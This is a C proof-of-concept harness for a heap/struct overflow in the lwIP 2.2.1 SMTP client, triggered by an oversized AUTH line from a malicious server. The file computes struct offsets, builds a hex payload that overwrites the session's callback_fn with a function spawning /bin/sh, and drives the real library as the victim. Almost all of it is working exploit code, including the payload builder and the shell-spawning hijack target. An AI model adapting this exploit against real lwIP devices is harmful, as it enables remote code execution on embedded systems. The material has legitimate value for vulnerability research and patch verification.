/*
 * Driver for the lwIP 2.2.1 SMTP-client AUTH-line overflow PoC.
 *
 * We initialize the (minimal) lwIP core, point altcp_posix at a
 * user-supplied SMTP server (ip:port), configure the real smtp client
 * with credentials, and call smtp_send_mail(). All transport and
 * vulnerable parsing runs through the real, unmodified lwIP source.
 *
 * Compile-time / runtime flow:
 *   ./victim <server_ip> <server_port>
 *
 *   1. altcp_posix_set_target(ip, port)
 *   2. smtp_set_server_addr(ip)
 *   3. smtp_set_server_port(port)
 *   4. smtp_set_auth(user, pass)
 *   5. smtp_send_mail(from, to, subject, body, cb, cb_arg)
 *        - smtp.c opens an altcp pcb (our shim)
 *        - shim connects() to the real SMTP server over TCP
 *        - shim's connected callback is called -> SMTP state machine
 *          sends EHLO via altcp_write -> kernel write -> server
 *        - main loop calls altcp_posix_pump() to drain server bytes
 *          into pbufs and dispatch them to smtp_tcp_recv()
 *
 * On the wire the server sends:
 *
 *   220 evil.local ESMTP\r\n
 *   ...EHLO accepted...
 *   250-evil.local Hello\r\n
 *   250-SIZE 1000000\r\n
 *   250-AUTH PLAIN LOGIN <PAYLOAD>\r\n      <- this line trips the bug
 *   250 OK\r\n
 *
 * The payload is built by build_payload() below to:
 *   - fill tx_buf with NOPs up to its 256-byte capacity
 *   - then write a NULL into struct smtp_session::p (skips pbuf_free)
 *   - then walk through the intermediate pointer fields with NULLs
 *   - then overwrite callback_fn with &pwn
 *   - then overwrite callback_arg with NULL
 *
 * When smtp.c later calls smtp_free()/smtp_close() the hijacked
 * callback_fn lands in pwn(), which execve()s /bin/sh.
 */

#include "lwip/opt.h"
#include "lwip/init.h"
#include "lwip/mem.h"
#include "lwip/apps/smtp.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <signal.h>
#include <stddef.h>

extern void altcp_posix_set_target(const char *ipv4, uint16_t port);
extern int  altcp_posix_pump(int timeout_ms);

/* Sys ticks for any lwIP timers we accidentally trip. */
u32_t sys_now(void) { return 0; }

/* The hijack target. After the overflow rewrites callback_fn -> &pwn,
 * smtp_free() in smtp.c calls fn(arg, result, srv_err, err) -> here.
 *
 * We pin pwn() to a fixed address via a linker section-start so the
 * function pointer in the payload is build-stable and free of bytes
 * that pbuf_memfind would mistake for the AUTH line's terminating
 * CRLF. The Makefile passes -Wl,--section-start=.pwn=0x500000. */
__attribute__((used, section(".pwn")))
static void pwn(void *arg, u8_t result, u16_t srv_err, int err)
{
    (void)arg; (void)result; (void)srv_err; (void)err;
    fprintf(stderr,
        "\n"
        "================================================================\n"
        "  [*] pwn() reached via overwritten smtp_session::callback_fn\n"
        "  [*] arg=%p result=%u srv_err=%u err=%d\n"
        "  [*] spawning /bin/sh ...\n"
        "================================================================\n\n",
        arg, (unsigned)result, (unsigned)srv_err, err);
    fflush(stderr);
    execl("/bin/sh", "sh", "-i", (char *)NULL);
    perror("execl");
    _exit(1);
}

/* Normal SMTP-done callback. Reached only if the exploit fails to
 * overwrite callback_fn (e.g. wrong offset, server didn't send AUTH). */
static void smtp_done_cb(void *arg, u8_t smtp_result, u16_t srv_err, err_t err)
{
    (void)arg;
    fprintf(stderr,
        "[harness] smtp_done_cb hit (result=%u srv_err=%u err=%d) -- "
        "exploit DID NOT take over callback_fn\n",
        (unsigned)smtp_result, (unsigned)srv_err, (int)err);
}

/* Layout twin for struct smtp_session (defined privately in smtp.c).
 * Must mirror smtp.c verbatim under the same lwipopts.h compile-time
 * config — otherwise offsetof() lies and the payload misses.
 *
 * We use it only for offsetof(); no field of this struct is ever
 * stored, allocated, or read against a real session. The real
 * struct smtp_session is allocated and used by smtp.c. */
enum smtp_session_state {
  SMTP_NULL, SMTP_HELO, SMTP_AUTH_PLAIN, SMTP_AUTH_LOGIN_UNAME,
  SMTP_AUTH_LOGIN_PASS, SMTP_AUTH_LOGIN, SMTP_MAIL, SMTP_RCPT,
  SMTP_DATA, SMTP_BODY, SMTP_QUIT, SMTP_CLOSED
};
struct smtp_session_layout {
  enum smtp_session_state state;
  u16_t timer;
  char  tx_buf[255 + 1];
  struct pbuf *p;
  const char *from;
  u16_t from_len;
  const char *to;
  u16_t to_len;
  const char *subject;
  u16_t subject_len;
  const char *body;
  u16_t body_len;
  u16_t body_sent;
  void (*callback_fn)(void *, u8_t, u16_t, err_t);
  void *callback_arg;
#if SMTP_COPY_AUTHDATA
  char *username;
  char *pass;
  char auth_plain[32 + 32 + 3];
  size_t auth_plain_len;
#endif
};

/* Build the malicious AUTH-line payload that pbuf_copy_partial() copies
 * into s->tx_buf. The starting byte goes to &s->tx_buf[0]; we want
 * bytes at offset (callback_fn - tx_buf) to land on s->callback_fn. */
static size_t build_payload(unsigned char *out, size_t cap, void (*hijack)(void *, u8_t, u16_t, int))
{
    size_t off_tx  = offsetof(struct smtp_session_layout, tx_buf);
    size_t off_p   = offsetof(struct smtp_session_layout, p);
    size_t off_cb  = offsetof(struct smtp_session_layout, callback_fn);
    size_t off_arg = offsetof(struct smtp_session_layout, callback_arg);

    size_t to_p   = off_p   - off_tx;   /* payload byte that lands on s->p */
    size_t to_cb  = off_cb  - off_tx;   /* payload byte that lands on s->callback_fn */
    size_t to_arg = off_arg - off_tx;   /* payload byte that lands on s->callback_arg */

    /* The full payload must cover [0..to_arg+8). */
    size_t need = to_arg + sizeof(void *);
    if (need > cap) {
        fprintf(stderr, "[harness] payload too big: need %zu cap %zu\n", need, cap);
        return 0;
    }

    /* Header: literal "AUTH " then the printable PLAIN/LOGIN tokens
     * smtp.c looks for via strstr(sep, "PLAIN"/"LOGIN"). sep = tx_buf+5,
     * so we want "PLAIN" and "LOGIN" to appear after byte 5. */
    static const char hdr[] = "AUTH PLAIN LOGIN ";
    size_t hdr_len = sizeof(hdr) - 1;
    memcpy(out, hdr, hdr_len);

    /* Fill the rest of tx_buf (and beyond) with 'A' so any field we
     * step on while crossing to callback_fn is overwritten with junk
     * (NUL terminator placed by smtp.c at tx_buf[copied] also lands
     * in junk, not in any pointer we care about). */
    memset(out + hdr_len, 'A', need - hdr_len);

    /* Slot 1: s->p -> NULL (so smtp_free() skips pbuf_free).
     * Slot 2: every intermediate pointer (from/to/subject/body/...) is
     * also NULL so nothing dereferences garbage between p and cb. */
    for (size_t pos = to_p; pos < to_cb; pos += sizeof(void *))
        memset(out + pos, 0, sizeof(void *));

    /* Slot 3: callback_fn -> &pwn (host-endian, native pointer). */
    void *cb_addr = (void *)(uintptr_t)hijack;
    memcpy(out + to_cb,  &cb_addr, sizeof(cb_addr));

    /* Slot 4: callback_arg -> NULL (pwn() ignores arg). */
    void *arg_addr = NULL;
    memcpy(out + to_arg, &arg_addr, sizeof(arg_addr));

    return need;
}

/* Receive the payload over the side channel (we encode it into the AUTH
 * line on the server side). The harness does NOT post-process bytes
 * before they reach lwIP — it just connects + drives lwIP. The bytes
 * have to be crafted server-side. We expose &pwn so the server knows
 * what to put in the AUTH-line trailer. */
static int print_payload_for_server(void)
{
    unsigned char payload[2048];
    size_t n = build_payload(payload, sizeof(payload), pwn);
    if (!n) return 1;

    /* Print one big hex blob: this is what the server should put in
     * its EHLO multiline as the AUTH-capabilities line. */
    printf("PAYLOAD_LEN %zu\nPAYLOAD_HEX ", n);
    for (size_t i = 0; i < n; i++) printf("%02x", payload[i]);
    printf("\nPWN_ADDR 0x%lx\n", (unsigned long)(uintptr_t)pwn);
    return 0;
}

int main(int argc, char **argv)
{
    /* Mode 1: print the payload (for the malicious server). */
    if (argc == 2 && strcmp(argv[1], "--print-payload") == 0)
        return print_payload_for_server();

    /* Mode 2: run as the lwIP SMTP victim. */
    if (argc != 3) {
        fprintf(stderr,
            "usage:\n"
            "  %s <server_ip> <server_port>     # run as SMTP client victim\n"
            "  %s --print-payload                # emit hex payload + &pwn\n",
            argv[0], argv[0]);
        return 1;
    }

    /* Don't let SIGPIPE kill us when the malicious server hangs up. */
    signal(SIGPIPE, SIG_IGN);

    const char *ip   = argv[1];
    uint16_t    port = (uint16_t)atoi(argv[2]);

    fprintf(stderr,
        "+--------------------------------------------------------------+\n"
        "|  lwIP 2.2.1 SMTP-client victim                               |\n"
        "|  Sending notification mail to %15s:%-5u           |\n"
        "+--------------------------------------------------------------+\n",
        ip, port);

    lwip_init();
    altcp_posix_set_target(ip, port);

    smtp_set_server_addr(ip);
    smtp_set_server_port(port);
    smtp_set_auth("victim", "hunter2");

    err_t e = smtp_send_mail(
        "victim@example.com",
        "ops@example.com",
        "lwIP SMTP test",
        "this is the message body\r\n",
        smtp_done_cb,
        NULL);
    if (e != ERR_OK) {
        fprintf(stderr, "[victim] smtp_send_mail returned %d\n", (int)e);
        return 1;
    }

    for (;;) {
        int r = altcp_posix_pump(1000);
        if (r < 0) break;
    }
    fprintf(stderr, "[victim] SMTP session ended cleanly (no overflow)\n");
    return 0;
}
